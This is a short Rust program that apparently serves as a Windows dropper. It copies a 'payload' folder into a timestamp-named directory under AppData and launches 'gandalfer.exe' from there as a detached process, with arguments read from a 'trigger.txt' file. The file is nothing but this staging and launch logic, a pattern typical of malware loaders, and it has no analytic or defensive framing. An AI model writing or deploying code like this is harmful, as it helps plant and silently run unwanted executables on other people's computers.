use dirs;
use fs_extra::dir::{CopyOptions, copy};
use std::os::windows::process::CommandExt;
use std::path::PathBuf;
use std::process::Command;
use std::time::{SystemTime, UNIX_EPOCH};
use std::{env, fs};

const DETACHED_PROCESS: u32 = 0x00000008;

fn get_unique_payload_dir(app_data_dir: &PathBuf) -> (PathBuf, &PathBuf) {
    // Obtain the AppData directory
    let uid = SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .expect("Time went backwards")
        .as_secs();
    (app_data_dir.join(format!("{}", uid)), app_data_dir)
}

fn get_copy_options() -> CopyOptions {
    // Set up copy options: overwrite existing files and copy recursively
    let mut options = CopyOptions::new();
    options.overwrite = true;
    options.copy_inside = true;
    options
}

fn copy_source_dir(current_dir: &PathBuf, unique_payload_dir: &PathBuf) {
    let source_dir = PathBuf::from(current_dir.join("payload"));
    let options = get_copy_options();

    // Perform the recursive copy
    copy(&source_dir, &unique_payload_dir, &options).expect("Failed to copy directory");
}

fn get_additional_paths (unique_payload_dir: &PathBuf, current_dir: &PathBuf) -> (PathBuf, String) {
    // Defining additional paths
    let payload_path = unique_payload_dir.join("gandalfer.exe");
    let trigger_path = current_dir.join("trigger.txt");
    let trigger_string = fs::read_to_string(&trigger_path).expect("Failed to read trigger file"); //Getting execution information
    (payload_path, trigger_string)
}

fn main() -> std::io::Result<()> {
    let current_dir = env::current_dir()?; //Get current directory
    let app_data_dir = dirs::data_dir().expect("Failed to locate AppData directory"); //Get app data directory

    let (unique_payload_dir, app_data_dir) = get_unique_payload_dir(&app_data_dir); //Getting unique payload directory
    copy_source_dir(&current_dir, &unique_payload_dir); //Executing the copy action

    // Defining additional paths
    let (payload_path, trigger_string) = get_additional_paths(&unique_payload_dir, &current_dir);

    // Execute the payload
    Command::new(payload_path)
        .creation_flags(DETACHED_PROCESS)
        .current_dir(app_data_dir.join(unique_payload_dir))
        .args(trigger_string.lines())
        .spawn()?;

    Ok(())
}
